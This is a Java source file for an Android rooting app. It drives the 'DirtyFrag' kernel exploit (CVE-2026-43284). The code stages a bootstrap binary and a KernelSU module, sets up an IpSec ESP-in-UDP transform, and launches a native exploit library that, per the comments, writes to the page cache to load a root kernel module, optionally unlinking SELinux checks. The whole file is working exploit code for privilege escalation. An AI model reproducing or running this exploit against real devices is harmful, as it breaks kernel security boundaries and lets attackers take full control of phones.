package dw.root;

import android.content.Context;
import android.content.SharedPreferences;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Build;

import java.io.BufferedReader;
import java.io.File;
import java.io.IOException;
import java.io.InputStreamReader;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.List;

/**
 * DirtyFrag (CVE-2026-43284) front-end, derived from DFRoot's ExploitRunner.
 *
 * The app creates an AES-CBC ESP-in-UDP transform through IpSecManager and
 * passes the kernel-allocated encap port / SPI / key to libdfengine.so, which
 * performs the page-cache writes and the crash_dump -> libc++ -> init ->
 * vendor_modprobe -> dfroot.ko bootstrap chain.
 */
final class DirtyFragEngine {

    private DirtyFragEngine() {}

    static int run(Context ctx, IReporter reporter, String suManagerPackage) throws Exception {
        if (Build.VERSION.SDK_INT < 28) {
            reporter.report("DirtyFrag needs Android 9+ (IpSecManager)\n");
            return 2;
        }
        if (new File("/dev/dfg").exists()) {
            reporter.report("already hooked (/dev/dfg exists), skipping\n");
            return 0;
        }
        String logTag = ExploitRunner.systemProperty("persist.log.tag", "");
        if (!logTag.isEmpty() && Character.toUpperCase(logTag.charAt(0)) == 'S') {
            reporter.report("ERROR: Developer Options -> 'Log buffer size' is Off. Change it and retry.\n");
            return 2;
        }
        String release = ExploitRunner.kernelRelease();
        String ksuAsset = ExploitRunner.nonGkiAsset(ctx, release);
        boolean nonGki = ksuAsset != null;

        String su = suManagerPackage;
        if (su == null) {
            SharedPreferences prefs = ctx.getSharedPreferences(ExploitRunner.PREFS_NAME, Context.MODE_PRIVATE);
            su = prefs.getString(ExploitRunner.PREF_SU_MANAGER, null);
        }
        if (su == null) {
            if (!nonGki) { reporter.report("no SU manager selected\n"); return 2; }
            su = "me.weishu.kernelsu";
        }

        File bin = new File(ctx.getApplicationInfo().nativeLibraryDir, "libdfengine.so");
        if (!bin.exists()) { reporter.report("libdfengine.so missing\n"); return 2; }

        // Stage bootstrap + ksud/kernelsu.ko + dwroot.conf in the
        // device-protected data dir (/data/user_de/0/dw.root), which
        // dfroot.ko's UMH shell probes.
        File dataDir = ctx.getFilesDir().getParentFile();
        if (dataDir == null) { reporter.report("no data dir\n"); return 2; }
        ExploitRunner.copy(new File(ctx.getApplicationInfo().nativeLibraryDir, "libbootstrap.so"),
                new File(dataDir, "bootstrap"));
        if (nonGki) {
            File ksuDst = new File(dataDir, "kernelsu.ko");
            try (java.io.InputStream in = ctx.getAssets().open(ksuAsset);
                 java.io.OutputStream out = new java.io.FileOutputStream(ksuDst)) {
                byte[] buf = new byte[16384];
                for (int n; (n = in.read(buf)) > 0; ) out.write(buf, 0, n);
            }
            ksuDst.setReadable(true, false);
            SharedPreferences p0 = ctx.getSharedPreferences(ExploitRunner.PREFS_NAME, Context.MODE_PRIVATE);
            boolean skipKsu = p0.getBoolean("skip_ksu", false);
            if (skipKsu) {
                // LSM-only mode: keep SELinux permission hooks unlinked, do not
                // load KernelSU (avoids its init-death panic on this kernel).
                File ksud = new File(dataDir, "ksud");
                if (ksud.exists()) ksud.delete();
                reporter.report("DirtyFrag: non-GKI LSM-only mode (skip KernelSU); SELinux checks will be unlinked\n");
            } else {
                // Best-effort: stage the manager's ksud so bootstrap can run
                // `ksud install` once the module is loaded.
                ExploitRunner.stageRootManagerBinary(ctx, su);
                reporter.report("DirtyFrag: non-GKI mode (" + release + "); bootstrap will run ksud late-load\n");
            }
        } else {
            String stagedKsud = ExploitRunner.stageRootManagerBinary(ctx, su);
            if (stagedKsud == null) {
                reporter.report("SU manager has no libksud.so/libapd.so: " + su + "\n");
                return 2;
            }
        }
        SharedPreferences prefs = ctx.getSharedPreferences(ExploitRunner.PREFS_NAME, Context.MODE_PRIVATE);
        ExploitRunner.writeRootConfig(ctx, su,
                prefs.getBoolean(ExploitRunner.PREF_SOFT_REBOOT, false),
                prefs.getBoolean("disable_modules", false),
                nonGki && prefs.getBoolean("skip_ksu", false));

        IpSecManager ipsec = (IpSecManager) ctx.getSystemService(Context.IPSEC_SERVICE);
        if (ipsec == null) throw new IllegalStateException("IpSecManager unavailable");

        IpSecManager.UdpEncapsulationSocket encapSock = ipsec.openUdpEncapsulationSocket();
        InetAddress loopback = InetAddress.getByName("127.0.0.1");
        IpSecManager.SecurityParameterIndex spiObj = ipsec.allocateSecurityParameterIndex(loopback);

        byte[] aesKey = new byte[32];
        new SecureRandom().nextBytes(aesKey);

        DatagramSocket senderSock = new DatagramSocket();
        int senderPort = senderSock.getLocalPort();
        senderSock.close();

        IpSecTransform transform = new IpSecTransform.Builder(ctx)
                .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, aesKey))
                .setIpv4Encapsulation(encapSock, senderPort)
                .buildTransportModeTransform(loopback, spiObj);

        try {
            List<String> cmd = new ArrayList<>();
            cmd.add(bin.getAbsolutePath());
            cmd.add("--encap-port"); cmd.add(String.valueOf(encapSock.getPort()));
            cmd.add("--sender-port"); cmd.add(String.valueOf(senderPort));
            cmd.add("--spi"); cmd.add(Integer.toUnsignedString(spiObj.getSpi()));
            cmd.add("--aes-key"); cmd.add(hex(aesKey));
            reporter.report("DirtyFrag: encap=" + encapSock.getPort() + " sender=" + senderPort
                    + " spi=0x" + Integer.toHexString(spiObj.getSpi()) + "\n");
            return ExploitRunner.runProcess(cmd, reporter, null);
        } finally {
            transform.close();
            spiObj.close();
            encapSock.close();
        }
    }

    private static String hex(byte[] b) {
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (byte x : b) sb.append(String.format("%02x", x));
        return sb.toString();
    }
}
